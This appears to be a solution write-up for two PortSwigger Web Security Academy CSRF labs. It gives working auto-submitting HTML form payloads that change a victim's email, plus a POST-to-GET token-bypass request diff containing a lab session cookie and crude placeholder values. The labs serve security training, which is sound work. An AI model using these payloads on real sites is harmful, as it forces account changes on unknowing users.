<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/csrf/lab-no-defenses):<br>CSRF vulnerability with no defenses

</summary>

- Solution

    1. Identify a functionality that can be triggered `/change-email` looks vulnerable.
    2. Export request to [https://tools.nakanosec.com/csrf/](https://tools.nakanosec.com/csrf/).
        ```html
        <html>
            <body>
                <form method="POST" action="https://0af700fc04e3d9c18277cefb001400fb.web-security-academy.net/my-account/change-email">
                    <input type="hidden" name="email" value="meow@meow.meow"/>
                    <input type="submit" value="Submit">
                    <script>
                    document.forms[0].submit();
                    </script>
                </form>
            </body>
            <html>
        ```
        JavaScript is added to cause the *submit* button to be pressed automatically.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method):<br>CSRF where token validation depends on request method

</summary>

- Solution

    1. Think of an action that the victim would not want to do by accident. `/change-email` would be one of that.
    2. **D**uplicate the POST request of `/change-email` and then change the method from *POST* to *GET*. Notice the request structure changes accordingly.
        ```diff
        from.txt                                                                          to.txt
        POST https://0ade007003060670815ca228002e0017.web-security-academy.net/my-accoun  GET https://0ade007003060670815ca228002e0017.web-security-academy.net/my-account
        t/change-email HTTP/2.0                                                           /change-email?email=fuck%40you.taha&csrf=fuck HTTP/2.0
        user-agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:132.0) Gecko/201001  user-agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:132.0) Gecko/201001
        01 Firefox/132.0                                                                  01 Firefox/132.0
        accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8           accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
        accept-language: en-US,en;q=0.5                                                   accept-language: en-US,en;q=0.5
        accept-encoding: gzip, deflate, br, zstd                                          accept-encoding: gzip, deflate, br, zstd
        content-type: application/x-www-form-urlencoded                                   content-type: application/x-www-form-urlencoded
        content-length: 59                                                                content-length: 0
        origin: https://0ade007003060670815ca228002e0017.web-security-academy.net         origin: https://0ade007003060670815ca228002e0017.web-security-academy.net
        referer: https://0ade007003060670815ca228002e0017.web-security-academy.net/my-ac  referer: https://0ade007003060670815ca228002e0017.web-security-academy.net/my-ac
        count?id=wiener                                                                   count?id=wiener
        cookie: session=EgpluRHe7PaskInbNTZIz7lIHmL4WLI8                                  cookie: session=EgpluRHe7PaskInbNTZIz7lIHmL4WLI8
        upgrade-insecure-requests: 1                                                      upgrade-insecure-requests: 1
        sec-fetch-dest: document                                                          sec-fetch-dest: document
        ---                                                                               ---
        sec-fetch-site: same-origin                                                       sec-fetch-site: same-origin
        sec-fetch-user: ?1                                                                sec-fetch-user: ?1
        priority: u=0, i                                                                  priority: u=0, i
        te: trailers                                                                      te: trailers

        email=fuck%40you.taha&csrf=GpriFZmJJnE0GTySsTN3OWtxq70qc0CJ

        ```
    3. When **r**eplaying the *GET* request with the changed csrf, the status code of the response is `302 FOUND`.
    4. E**x4**port the raw_request to a file and create a poc at [https://tools.nakanosec.com/csrf/](https://tools.nakanosec.com/csrf/).
    5. Make sure to add an auto-submit script.
        ```javascript
        document.forms[0].submit();
        ```
    6. Finally the payload.
        ```html
        <html>
            <body>
                <form method="GET" action="https://0ade007003060670815ca228002e0017.web-security-academy.net/my-account/change-email?email=sex@you.taha&csrf=sex">
                    <input type="hidden" name="email" value="sex@you.taha"/>
                    <input type="hidden" name="csrf" value="sex"/>
                    <input type="submit" value="Submit">
                    <script>
                    document.forms[0].submit();
                    </script>
                </form>
            </body>
            <html>
        ```
    Note: make sure you play with the email addresses in the lab because sometimes the payload doesn't work if it's your own or vice versa.

</details>
